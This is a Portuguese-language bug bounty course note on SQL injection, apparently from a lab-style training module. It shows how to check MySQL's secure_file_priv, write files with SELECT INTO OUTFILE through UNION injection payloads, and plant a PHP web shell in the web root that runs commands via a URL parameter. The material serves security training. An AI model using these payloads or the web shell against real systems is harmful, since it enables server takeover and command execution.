---
tipo: curso
notion_id: 1c3b843c69aa81aea594de655a0ad3c1
fonte_url: https://app.notion.com/p/1c3b843c69aa81aea594de655a0ad3c1
titulo_original: Writing Files
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQL Injection Fundamentals
- SQL Injection Notes
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:41:29.710Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQL Injection Fundamentals/SQL Injection Notes/Writing Files 1c3b843c69aa81aea594de655a0ad3c1.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQL Injection Fundamentals
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Writing Files

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQL Injection Fundamentals|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Página: 15
Assunto: Exploitations

### Escrevendo Arquivos no Servidor Back-end

Quando se trata de escrever arquivos no servidor back-end, isso se torna muito mais restrito nos SGBDs modernos, pois podemos usar isso para escrever um web shell no servidor remoto, conseguindo assim a execução de código e assumindo o controle do servidor. É por isso que os SGBDs modernos desativam a escrita de arquivos por padrão e requerem certos privilégios para que os DBAs escrevam arquivos. Antes de escrever arquivos, devemos primeiro verificar se temos direitos suficientes e se o SGBD permite a escrita de arquivos.

### Privilégios para Escrever Arquivos

Para poder escrever arquivos no servidor back-end usando um banco de dados MySQL, precisamos de três coisas:

- Usuário com privilégio FILE habilitado
- Variável global `secure_file_priv` do MySQL não habilitada
- Acesso de gravação ao local onde queremos escrever no servidor back-end

Já descobrimos que nosso usuário atual tem o privilégio FILE necessário para escrever arquivos. Agora devemos verificar se o banco de dados MySQL tem esse privilégio. Isso pode ser feito verificando a variável global `secure_file_priv`.

### secure_file_priv

A variável `secure_file_priv` é usada para determinar de onde ler/escrever arquivos. Um valor vazio nos permite ler arquivos de todo o sistema de arquivos. Caso contrário, se um determinado diretório estiver configurado, só podemos ler da pasta especificada pela variável. Por outro lado, NULL significa que não podemos ler/escrever de nenhum diretório. O MariaDB tem essa variável configurada como vazia por padrão, o que nos permite ler/escrever em qualquer arquivo se o usuário tiver o privilégio FILE. No entanto, o MySQL usa `/var/lib/mysql-files` como a pasta padrão. Isso significa que ler arquivos através de uma injeção MySQL não é possível com as configurações padrão. Pior ainda, algumas configurações modernas têm como padrão NULL, significando que não podemos ler/escrever arquivos em qualquer lugar do sistema.

Vamos ver como podemos descobrir o valor de `secure_file_priv`. No MySQL, podemos usar a seguinte consulta para obter o valor dessa variável:

```sql
SHOW VARIABLES LIKE 'secure_file_priv';
```

No entanto, como estamos usando uma injeção UNION, temos que obter o valor usando uma instrução SELECT. Isso não deve ser um problema, já que todas as variáveis e a maioria das configurações estão armazenadas no banco de dados `INFORMATION_SCHEMA`. As variáveis globais do MySQL estão armazenadas em uma tabela chamada `global_variables` e, conforme a documentação, esta tabela tem duas colunas `variable_name` e `variable_value`.

Temos que selecionar essas duas colunas dessa tabela no banco de dados `INFORMATION_SCHEMA`. Existem centenas de variáveis globais em uma configuração MySQL, e não queremos recuperar todas elas. Vamos então filtrar os resultados para mostrar apenas a variável `secure_file_priv`, usando a cláusula WHERE que aprendemos em uma seção anterior.

A consulta SQL final é a seguinte:

```sql
SELECT variable_name, variable_value FROM information_schema.global_variables where variable_name="secure_file_priv"
```

De forma semelhante a outras consultas de injeção UNION, podemos obter o resultado da consulta acima com a seguinte carga útil. Lembre-se de adicionar duas colunas a mais `1` e `4` como dados inúteis para ter um total de 4 colunas:

```sql
cn' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name="secure_file_priv"-- -
```

![[99 - Anexos/GDS Defence/attachments/9823b728-627f-44b6-b3c1-ee56013200f7/Screenshot_2024-07-09_17-57-42.png]]

### SELECT INTO OUTFILE

Agora que confirmamos que nosso usuário pode escrever arquivos no servidor back-end, vamos tentar fazer isso usando a instrução `SELECT .. INTO OUTFILE`. A instrução `SELECT INTO OUTFILE` pode ser usada para escrever dados de consultas SELECT em arquivos. Isso é geralmente usado para exportar dados de tabelas.

Para usá-la, podemos adicionar `INTO OUTFILE '...'` após nossa consulta para exportar os resultados para o arquivo especificado. O exemplo abaixo salva a saída da tabela `users` no arquivo `/tmp/credentials`:

```
SELECT * from users INTO OUTFILE '/tmp/credentials';
```

Se formos ao servidor back-end e utilizarmos o comando `cat` no arquivo, veremos o conteúdo da tabela:

```
Gabriel D@htb[/htb]$ cat /tmp/credentials

1       admin   392037dbba51f692776d6cefb6dd546d
2       newuser 9da2c9bcdf39d8610954e0e11ea8f45f
```

Também é possível selecionar strings diretamente em arquivos, permitindo-nos escrever arquivos arbitrários no servidor back-end.

```sql
SELECT 'this is a test' INTO OUTFILE '/tmp/test.txt';
```

Quando utilizamos o comando `cat` no arquivo, veremos o texto:

```
Gabriel D@htb[/htb]$ cat /tmp/test.txt

this is a test
```

```
Gabriel D@htb[/htb]$ ls -la /tmp/test.txt

-rw-rw-rw- 1 mysql mysql 15 Jul  8 06:20 /tmp/test.txt
```

Como podemos ver acima, o arquivo `test.txt` foi criado com sucesso e é de propriedade do usuário `mysql`.

Dica: Exportações avançadas de arquivos utilizam a função `FROM_BASE64("base64_data")` para poder escrever arquivos longos/avançados, incluindo dados binários.

### Escrevendo Arquivos através de Injeção SQL

Vamos tentar escrever um arquivo de texto no diretório raiz da web e verificar se temos permissões de escrita. A consulta abaixo deve escrever `file written successfully!` no arquivo `/var/www/html/proof.txt`, que podemos então acessar na aplicação web:

```sql
select 'file written successfully!' into outfile '/var/www/html/proof.txt'
```

Nota: Para escrever um web shell, devemos saber o diretório raiz da web para o servidor web (ou seja, o diretório raiz da web). Uma maneira de encontrá-lo é usar `load_file` para ler a configuração do servidor, como a configuração do Apache encontrada em `/etc/apache2/apache2.conf`, a configuração do Nginx em `/etc/nginx/nginx.conf`, ou a configuração do IIS em `%WinDir%\\System32\\Inetsrv\\Config\\ApplicationHost.config`, ou podemos procurar online por outros locais de configuração possíveis. Além disso, podemos executar uma varredura de fuzzing e tentar escrever arquivos em diferentes possíveis diretórios raiz da web, usando esta wordlist para Linux ou esta wordlist para Windows. Finalmente, se nada disso funcionar, podemos usar os erros do servidor exibidos para nós e tentar encontrar o diretório web dessa maneira.

A carga útil da injeção UNION seria a seguinte:

```sql
cn' union select 1,'file written successfully!',3,4 into outfile '/var/www/html/proof.txt'-- -
```

![[99 - Anexos/GDS Defence/attachments/cb652e85-c33d-4b0b-9756-afc56cf154e0/Screenshot_2024-07-09_18-00-14.png]]

Não vemos nenhum erro na página, o que indica que a consulta foi bem-sucedida. Verificando o arquivo `proof.txt` no diretório raiz da web, vemos que ele realmente existe:

![[99 - Anexos/GDS Defence/attachments/900ef4d8-277c-4675-af64-b9a753d87654/Screenshot_2024-07-09_18-00-58.png]]

Nota: Vemos a string que despejamos junto com '1', '3' antes dela e '4' depois dela. Isso ocorre porque todo o resultado da consulta `UNION` foi escrito no arquivo. Para tornar a saída mais limpa, podemos usar `""` em vez de números.

### Escrevendo um Web Shell

Tendo confirmado as permissões de escrita, podemos prosseguir e escrever um web shell PHP na pasta raiz da web. Podemos escrever o seguinte web shell PHP para poder executar comandos diretamente no servidor back-end:

```php
<?php system($_REQUEST[0]); ?>
```

Podemos reutilizar nossa carga útil de injeção UNION anterior, e mudar a string para a acima, e o nome do arquivo para `shell.php`:

```sql
cn' union select "",'<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/html/shell.php'-- -
```

![[99 - Anexos/GDS Defence/attachments/0d29c585-75b5-442f-a8f5-f9f34f96dea2/Screenshot_2024-07-09_18-02-00.png]]

Mais uma vez, não vemos nenhum erro, o que significa que a escrita do arquivo provavelmente funcionou. Isso pode ser verificado navegando até o arquivo `/shell.php` e executando comandos via o parâmetro `0`, com `?0=id` em nossa URL:
[Imagem citada na nota original, mas ausente na exportação de anexos.]
A saída do comando `id` confirma que temos execução de código e estamos rodando como o usuário `www-data`.
